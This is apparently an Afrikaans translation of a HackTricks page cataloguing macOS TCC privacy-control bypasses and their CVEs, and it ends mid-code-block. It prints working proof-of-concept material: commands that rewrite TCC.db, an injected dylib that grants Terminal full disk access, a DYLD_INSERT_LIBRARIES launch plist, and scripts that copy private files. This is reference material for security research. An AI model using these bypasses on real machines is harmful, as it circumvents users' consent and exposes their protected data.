# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>macOS TCC-omseilings

{{#include ../../../../../banners/hacktricks-training.md}}

Vir TCC-toestemmingberging en die toeskrywing van Automation-sender/teiken, sien die [macOS TCC-oorsig](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>Volgens funksionaliteit

### <span class="translation-source-anchor" id="write-bypass"></span>Omseiling van skryftoegang

Dit is nie ’n omseiling nie, dis bloot hoe TCC werk: **Dit beskerm nie teen skryf nie**. As Terminal **nie toegang het om die lessenaar van ’n gebruiker te lees nie, kan dit steeds daarin skryf**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

Die **uitgebreide kenmerk `com.apple.macl`** word by die nuwe **lêer** gevoeg om die **program wat dit geskep het** leesregte te gee.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>TCC-klikjakkals

Dit is moontlik om **’n venster oor die TCC-aanporboodskap te plaas** sodat die gebruiker dit **aanvaar** sonder om dit agter te kom. Jy kan ’n PoC vind in [**TCC-ClickJacking**](https://github.com/breakpointHQ/TCC-ClickJacking).<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>TCC-versoek onder ’n arbitrêre naam

’n Aanvaller kan **programme met enige naam skep** (bv. Finder, Google Chrome...) in die **`Info.plist`** en dit laat versoek om toegang tot ’n TCC-beskermde ligging. Die gebruiker sal dink dat die wettige toepassing hierdie toegang versoek.\
Verder is dit moontlik om **die wettige toepassing uit die Dock te verwyder en die vals een daar te plaas**, sodat dit, wanneer die gebruiker op die vals een klik (wat dieselfde ikoon kan gebruik), die wettige toepassing kan aanroep, TCC-toestemmings kan versoek en wanware kan uitvoer, waardeur die gebruiker glo dat die wettige toepassing die toegang versoek het.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Meer inligting en PoC by:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>SSH-omseiling

By verstek het toegang via **SSH vroeër “Volledige skyftoegang” gehad**. Om dit te deaktiveer, moet dit in die lys verskyn, maar gedeaktiveer wees (as jy dit uit die lys verwyder, word daardie voorregte nie verwyder nie):<sup>[[2]](#references)</sup>

![TCC-versoek onder ’n arbitrêre naam - SSH-omseiling: By verstek het toegang via SSH vroeër “Volledige skyftoegang” gehad. Om dit te deaktiveer, moet dit in die lys verskyn, maar gedeaktiveer wees (as jy dit...](<../../../../../images/image (1077).png>)

Hier is voorbeelde van hoe sommige **wanware hierdie beskerming kon omseil**:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Let daarop dat jy nou **Volledige skyftoegang** nodig het om SSH te kan aktiveer

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Hanteer uitbreidings - CVE-2022-26767

Die kenmerk **`com.apple.macl`** word aan lêers toegeken om **’n sekere toepassing toestemming te gee om dit te lees.** Hierdie kenmerk word gestel wanneer ’n lêer oor ’n toepassing **gesleep\&en neergesit** word, of wanneer ’n gebruiker ’n lêer **dubbeldruk** om dit met die **verstektoepassing** oop te maak.

’n Gebruiker kan dus **’n kwaadwillige toepassing registreer** om alle uitbreidings te hanteer en Launch Services aanroep om enige lêer **oop te maak** (sodat die kwaadwillige toepassing toestemming kry om dit te lees).<sup>[[23]](#references)</sup>

### iCloud

Met die regte **`com.apple.private.icloud-account-access`** is dit moontlik om met die **`com.apple.iCloudHelper`** XPC-diens te kommunikeer, wat **iCloud-tokens sal verskaf**.

**iMovie** en **Garageband** het hierdie regte en ander gehad wat dit toegelaat het.

Vir meer **inligting** oor die uitbuiting om **iCloud-tokens te kry** deur middel van daardie regte, kyk na die praatjie: [**#OBTS v5.0: "What Happens on your Mac, Stays on Apple's iCloud?!" - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Spotlight-invoerderlek via Darwin-kennisgewingname

’n Spotlight-invoerder kan die lêer lees wat Spotlight aan sy `GetMetadataForFile`-terugroepfunksie deurgee, selfs wanneer ’n gewone proses sonder volle skyftoegang dit nie kan lees nie. Anders as [kode-inspuiting in ’n TCC-gemagtigde proses](../macos-tcc-credential-and-data-theft.md), vereis dit ’n plaaslike vastrapplek wat ’n invoerder kan installeer, asook ’n ooreenstemmende Spotlight-indekseringsgebeurtenis. Die invoerder is in ’n sandbox, maar Darwin-kennisgewings wat net name bevat, kan grepe na ’n luisteraar buite daardie sandbox dra. Dit is ’n datalek-kanaal, nie ’n roete na worteltoegang of arbitrêre lêertoegang vanuit die invoerder nie.<sup>[[24]](#references)</sup>

Verklaar die teikenlêertipe onder `CFBundleDocumentTypes` → `LSItemContentTypes` in die invoerder se `Info.plist`, en installeer dan die bondel in `~/Library/Spotlight/` of ’n toepassing se `Contents/Library/Spotlight/`. Kontroleer registrasie met `mdimport -L`. Die [Spotlight-invoerder-afdeling](../../../../macos-auto-start-locations.md#spotlight-plugins) behandel bondelplasing en lêertipepassing. Die invoerder ontvang slegs lêers waarvoor Spotlight dit kies; ’n bestaande invoerder geniet gewoonlik voorkeur. Op macOS 26 Tahoe het `mdimport -i` volgens die gerapporteerde toetse nie betroubaar onmiddellike rekursiewe indeksering afgedwing nie, terwyl `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` ’n versoek gerig het om UTIs wat deur daardie invoerder opgeëis word, weer in te voer.<sup>[[24]](#references)</sup>

Begin vir ’n kanaaltoets ’n luisteraar buite die sandbox met `notifyutil -w TEST_TEST_TEST`, en stuur dan ’n kennisgewing met `CFNotificationCenterGetDarwinNotifyCenter()` en ’n `NULL`-objek en `userInfo`. Anders as ’n verspreide kennisgewing met ’n `userInfo`-loonvrag, het die Darwin-kennisgewing slegs sy naam. Vir binêre data, registreer die eksterne luisteraar vir desimale name `0` tot `255` met `notify_register_dispatch`; koppel elke terugroepfunksie se registrasie aan sy greepwaarde. Lees binne `GetMetadataForFile` slegs die Spotlight-verskafte `pathToFile` en stuur elke greep as ’n desimale kennisgewingnaam:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

Die luisteraar rekonstrueer die grepreeks in plaas daarvan om self die TCC-beskermde lêer te lees. Die gepubliseerde PoC het die eerste 64 grepe van `knowledgeC.db` van ’n terminaal sonder FDA teruggekry, met SIP geaktiveer op macOS 26. Dit is ’n laebandwydte-kanaal en nie ’n betroubare metode vir grootmaatkopiëring nie: Spotlight sal dalk nie ’n teikenlêer indekseer of herindekseer nie, en gelyktydige invoerderinstansies kan kennisgewingstrome deurmekaar laat loop. Sien [macOS Sandbox Debug & Bypass](../../macos-sandbox/macos-sandbox-debug-and-bypass/) vir ander meganismes wat sandbox-grense oorbrug.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Outomatisering

’n Toepassing met die **`kTCCServiceAppleEvents`** -toestemming sal **ander toepassings kan beheer**. Dit beteken dat dit **die toestemmings wat aan die ander toepassings verleen is, kan misbruik**.<sup>[[2]](#references)</sup>

Vir meer inligting oor Apple-skripte, kyk na:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Byvoorbeeld, as ’n app **outomatiseringstoestemming oor `iTerm`** het, byvoorbeeld in hierdie voorbeeld, het **`Terminal`** toegang tot iTerm:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>Oor iTerm

Terminal, wat nie FDA het nie, kan iTerm aanroep, wat dit wel het, en dit gebruik om aksies uit te voer:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Oor Finder

Of as ’n app toegang tot Finder het, kan dit ’n skrip soos hierdie een uitvoer:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Volgens app-gedrag

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

Die gebruikerruimte-**tccd-daemon** het die **`HOME`** -**omgewings** veranderlike gebruik om die TCC-gebruikersdatabasis hier te bereik: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

Volgens [hierdie Stack Exchange-plasing](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686), en omdat die TCC-daemon via `launchd` binne die huidige gebruiker se domein loop, is dit moontlik om **alle omgewingsveranderlikes te beheer** wat daaraan deurgegee word.<sup>[[19]](#references)</sup>\
Dus kon ’n **aanvaller die `$HOME`-omgewings** veranderlike in **`launchctl`** stel om na ’n **beheerde** **gids** te wys, die **TCC** -daemon **herbegin** , en dan die **TCC-databasis direk wysig** om homself **elke beskikbare TCC-reg** te gee sonder om die eindgebruiker ooit te vra.<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - Notas

Notas het toegang gehad tot TCC-beskermde liggings, maar ’n nuutgeskepte nota is **op ’n nie-beskermde ligging gestoor**. ’n Aanvaller kon Notes dus vra om ’n beskermde lêer na ’n nota te kopieer en dan die resulterende data vanaf die nie-beskermde ligging te verkry:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 - Translokasie

Die binêre lêer `/usr/libexec/lsd` met die biblioteek `libsecurity_translocate` het die reg `com.apple.private.nullfs_allow` gehad, wat dit toegelaat het om ’n **nullfs** -montering te skep, en het die reg `com.apple.private.tcc.allow` gehad met **`kTCCServiceSystemPolicyAllFiles`** om toegang tot alle lêers te verkry.

Dit was moontlik om die kwarantynkenmerk by “Library” te voeg, die **`com.apple.security.translocation`** -XPC-diens aan te roep, waarna dit Library na **`$TMPDIR/AppTranslocation/d/d/Library`** sou karteer, waar toegang tot al die dokumente binne Library **verkry** kon word.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - FileProvider-simboliese-skakel-resies

Programme wat lêerbewerkings aan ’n **bevoorregte helper** oorlaat (hier **`fileproviderd`** / `Files.app`), kopieer of skuif items **namens die gebruiker**, sodat die kopie met die helper se voorregte uitgevoer word eerder as dié van die oproeper.

Jamf Threat Labs het gewys dat die simboliese-skakelvalidasie wat voor die bewerking uitgevoer word, **deur ’n resies gekompromitteer** kan word: in plaas daarvan om die simboliese skakel op die **laaste** padkomponent te plaas (wat nagegaan word), vervang die aanvaller ’n **tussenliggende** gids in die pad **nadat die kopie reeds begin het**. Die bevoorregte helper volg dan die aanvallerbeheerde skakel en lees/skryf na TCC-beskermde liggings **sonder om ooit ’n versoekvenster te wys**.<sup>[[5]](#references)</sup>

Gidse waarvan die pad **nie** deur ’n ewekansige UUID beskerm word nie (byvoorbeeld `~/Library/Mobile Documents/com~apple~CloudDocs`), is die maklikste teikens, omdat die aanvaller die volledige pad kan voorspel om die resies uit te voer.

> [!TIP]
> Dit is die algemene patroon waarna jy moet soek: **enige bevoorregte proses wat ’n pad meer as een keer oplos** (kontroleer-dan-gebruik, of `rename()`/`copyfile()` wat die bron en bestemming afsonderlik oplos) kan uitgebuit word deur ’n gids halfpad deur die pad te vervang. Slegs `O_NOFOLLOW_ANY`, `openat()` op ’n reeds oopgemaakte gids-FD, of `realpath()` + herbevestiging sluit die tydvenster werklik.

Meer inligting in [**die Jamf Threat Labs-verslag**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3` kan met `SQLITE_ENABLE_SQLLOG` gebou word, wat ’n logboekhaak byvoeg wat deur omgewingsveranderlikes aangedryf word ([upstream `test_sqllog.c`](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – vir **elke databasis wat oopgemaak word**, word ’n **kopie van die databasislêer** en ’n logboek van die SQL-stellings in `path` geskryf (die gids moet reeds bestaan).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – maak **elke keer ’n nuwe kopie** wanneer ’n databasis oopgemaak of aangeheg word, eerder as om een te hergebruik.
- **`SQLITE_SQLLOG_CONDITIONAL`** – teken ’n verbinding slegs aan as ’n `<database>-sqllog`-lêer langs die hoofdatabasis bestaan.

As jy hierdie veranderlike in ’n proses kan inspuit wat **FDA** het en SQLite-databasisse oopmaak, sal dit met graagte **daardie beskermde databasisse kopieer** na ’n gids wat jy beheer. Omdat die bestemmingslêernaam afgelei word van data wat deur die aanvaller beheer word, verander ’n **simboliese skakel wat by die bestemming geplaas is** dieselfde primitief in ’n **willekeurige lêerskrywing** met die teikenproses se voorregte.

### **SQLITE_AUTO_TRACE**

As die omgewingsveranderlike **`SQLITE_AUTO_TRACE`** gestel is, sal die biblioteek **`libsqlite3.dylib`** begin om al die SQL-navrae **aan te teken** . Baie toepassings het hierdie biblioteek gebruik, dus was dit moontlik om al hul SQLite-navrae aan te teken.<sup>[[22]](#references)</sup>

Verskeie Apple-toepassings het hierdie biblioteek gebruik om toegang tot TCC-beskermde inligting te verkry.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Soek na omgewingsveranderlikegedrewe lêerskrywings

Die twee vorige voorbeelde is gevalle van dieselfde algemene tegniek, en dit is die moeite werd om na meer te soek: **raamwerke wat in TCC-bevoorregte toepassings gelaai word, stel dikwels ontfoutings-/logboekomgewingsveranderlikes beskikbaar wat die proses ’n lêer by ’n pad wat deur die oproeper beheer word, laat skep**.

Werkvloei om hulle te vind:

1. Kies ’n teiken met FDA of ’n ander waardevolle TCC-toestemming (`Music`, `TV`, `Terminal`, MDM-agente...) en lys die raamwerke waarna dit skakel (`otool -L`, `vmmap`).
2. Deursoek daardie raamwerke vir `getenv`-stringe: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Stel kandidaatveranderlikes met `launchctl setenv NAME /path/you/control`, begin die toepassing en kyk wat dit op die lêerstelsel doen met `fs_usage -w -f filesys <pid>` of `sudo fs_usage | grep <path>`.
4. As die proses ’n lêer in jou gids **skep of hernoem** , het jy ’n skryfprimitief: wys die bestemming na ’n simboliese skakel (of wedloop met ’n tussenliggende gids, soos in CVE-2024-44131 hierbo) om dit na `~/Library/Application Support/com.apple.TCC/TCC.db` te herlei.

> [!TIP]
> Twee dinge beperk dit. Eerstens word **`DYLD_*`-veranderlikes geïgnoreer vir binaries met ’n verharde looptydomgewing** tensy die toepassing die [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)-toestemming insluit ("’n Booleaanse waarde wat aandui of die toepassing deur dinamiese skakelaaromgewingsveranderlikes beïnvloed kan word, wat jy kan gebruik om kode in jou toepassing se proses in te spuit") — sien ook [Notarization: the hardened runtime](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). Tweedens verwyder Apple individuele raamwerk-ontfoutingsveranderlikes sodra dit aangemeld word, so ’n veranderlike wat in een macOS-vrystelling gewerk het, is dikwels in die volgende een weg. As ’n toepassing stilweg weier om te begin nadat jy een gestel het, beskou daardie veranderlike as reeds gefiltreer.<sup>[[7]](#references)[[8]](#references)</sup>

Kyk na [macOS Dyld Hijacking & DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) vir die ooreenstemmende truuk met skakelaarveranderlikes.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Apple-afstandwerkskerm

As root kon jy hierdie diens aktiveer, en die **ARD-agent sal volle skyftoegang hê** , wat ’n gebruiker dan kan misbruik om dit ’n nuwe **TCC-gebruikersdatabasis** te laat kopieer.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>Via **NFSHomeDirectory**

TCC gebruik ’n databasis in die gebruiker se TUIS-vouer om toegang tot hulpbronne wat spesifiek vir die gebruiker is, te beheer by **$HOME/Library/Application Support/com.apple.TCC/TCC.db**.\
As die gebruiker dus daarin slaag om TCC te herbegin met ’n $HOME-omgewingsveranderlike wat na ’n **ander vouer** wys, kan die gebruiker ’n nuwe TCC-databasis skep by **/Library/Application Support/com.apple.TCC/TCC.db** en TCC mislei om enige TCC-toestemming aan enige toepassing toe te ken.

> [!TIP]
> Let daarop dat Apple die instelling gebruik wat in die gebruiker se profiel in die **`NFSHomeDirectory`** -kenmerk gestoor is vir die **waarde van `$HOME`**; as jy dus ’n toepassing in die gedrang bring wat toestemming het om hierdie waarde te wysig (**`kTCCServiceSystemPolicySysAdminFiles`**), kan jy hierdie opsie met ’n TCC-omseiling **wapenmaak** .

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - Gidsnutsprogram](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

Die **eerste POC** gebruik [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) en [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) om die gebruiker se **TUIS** -vouer te wysig.

1. Kry ’n _csreq_ -blob vir die teikentoepassing.
2. Plaas ’n vals _TCC.db_ -lêer met die vereiste toegang en die _csreq_ -blob.
3. Voer die gebruiker se Directory Services-inskrywing uit met [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Wysig die Directory Services-inskrywing om die gebruiker se tuisgids te verander.
5. Voer die gewysigde Directory Services-inskrywing in met [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Stop die gebruiker se _tccd_ en herlaai die proses.

Die tweede POC het **`/usr/libexec/configd`** gebruik, wat `com.apple.private.tcc.allow` met die waarde `kTCCServiceSystemPolicySysAdminFiles` gehad het.\
Dit was moontlik om **`configd`** met die **`-t`** -opsie uit te voer; ’n aanvaller kon ’n **pasgemaakte bundel spesifiseer om te laai**. Die uitbuiting **vervang** dus die **`dsexport`** - en **`dsimport`** -metode om die gebruiker se tuisgids te verander met ’n **`configd`-kode-inspuiting**.

Vir meer inligting, kyk na die [**oorspronklike verslag**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Deur proses-inspuiting

Daar is verskillende tegnieke om kode in ’n proses in te spuit en die TCC-voorregte daarvan te misbruik:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

Die mees algemene proses-inspuiting wat gevind is om TCC te omseil, is boonop via **inproppe (laai biblioteek)**.\
Inproppe is ekstra kode, gewoonlik in die vorm van biblioteke of plist-lêers, wat deur die **hooftoepassing gelaai** sal word en binne die konteks daarvan uitgevoer sal word. As die hooftoepassing dus toegang tot TCC-beperkte lêers gehad het (via toegekende toestemmings of regte), sal die **pasgemaakte kode dit ook hê**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - Gidsnutsprogram

Die toepassing `/System/Library/CoreServices/Applications/Directory Utility.app` het die reg **`kTCCServiceSystemPolicySysAdminFiles`** gehad, het inproppe met die **`.daplug`** -uitbreiding gelaai en **het nie die geharde** looptyd gehad nie.

Om hierdie CVE te bewapen, word die **`NFSHomeDirectory`** **verander** (deur die vorige reg te misbruik) om **die gebruiker se TCC-databasis oor te neem** en TCC te omseil.

Vir meer inligting, kyk na die [**oorspronklike verslag**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

Die binêre lêer **`/usr/sbin/coreaudiod`** het die regte `com.apple.security.cs.disable-library-validation` en `com.apple.private.tcc.manager` gehad. Die eerste een het **kode-inspuiting toegelaat** en die tweede een het dit toegang gegee om **TCC te bestuur**.

Hierdie binêre lêer kon **derdeparty-inproppe** uit die vouer `/Library/Audio/Plug-Ins/HAL` laai. Dit was dus moontlik om ’n inprop te **laai en die TCC-toestemmings te misbruik** met hierdie PoC:<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Vir meer inligting, kyk na die [**oorspronklike verslag**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Inproppe vir die Device Abstraction Layer (DAL)

Stelseltoepassings wat kamerastrome via Core Media I/O oopmaak (toepassings met **`kTCCServiceCamera`**) laai **hierdie inproppe binne die proses** vanaf `/Library/CoreMediaIO/Plug-Ins/DAL` (nie deur SIP beperk nie).

Om bloot ’n biblioteek met die algemene **konstruktor** daar te stoor, sal werk om **kode in te spuit**.

Verskeie Apple-toepassings was hiervoor kwesbaar.

### Firefox

Die Firefox-toepassing het die regte `com.apple.security.cs.disable-library-validation` en `com.apple.security.cs.allow-dyld-environment-variables` gehad:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Vir meer inligting oor hoe om dit maklik te ontgin, [**kyk na die oorspronklike verslag**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

Die binêre lêer `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` het die regte **`com.apple.private.tcc.allow`** en **`com.apple.security.get-task-allow`** gehad, wat dit moontlik gemaak het om kode in die proses in te spuit en die TCC-voorregte te gebruik.

### CVE-2023-26818 - Telegram

Telegram het die toestemmings **`com.apple.security.cs.allow-dyld-environment-variables`** en **`com.apple.security.cs.disable-library-validation`** gehad, daarom was dit moontlik om dit te misbruik om **toegang tot sy toestemmings te verkry** , soos om met die kamera op te neem. Jy kan [**die loonvrag in die uiteensetting vind**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Let daarop dat ’n **pasgemaakte plist** geskep is om hierdie biblioteek in te spuit deur die omgewingsveranderlike te gebruik om ’n biblioteek te laai, en **`launchctl`** is gebruik om dit te begin:<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>By oop aanroepe

Dit is moontlik om **`open`** aan te roep selfs wanneer dit in ’n sandbox is

### <span class="translation-source-anchor" id="terminal-scripts"></span>Terminal-skripte

Dit is redelik algemeen om Terminal **Volledige skyftoegang (FDA)** te gee, ten minste op rekenaars wat deur tegniese mense gebruik word. Dit is ook moontlik om **`.terminal`** -skripte daarmee aan te roep.

**`.terminal`** -skripte is plist-lêers soos hierdie een, met die opdrag wat uitgevoer moet word in die **`CommandString`** -sleutel:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

’n Toepassing kan ’n Terminal-skrip op ’n plek soos /tmp skryf en dit met ’n opdrag soos hierdie begin:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Deur te monteer

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - mount_apfs TCC-omseiling en voorregverhoging

**Enige gebruiker** (selfs gebruikers sonder voorregte) kan ’n Time Machine-kiekie skep en monteer en **TOEGANG TOT AL die lêers** in daardie kiekie verkry.\
Die **enigste vereiste voorreg** is dat die gebruikte toepassing (soos `Terminal`) **Volledige skyftoegang** (FDA) (`kTCCServiceSystemPolicyAllfiles`) moet hê; dit moet deur ’n administrateur toegestaan word.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
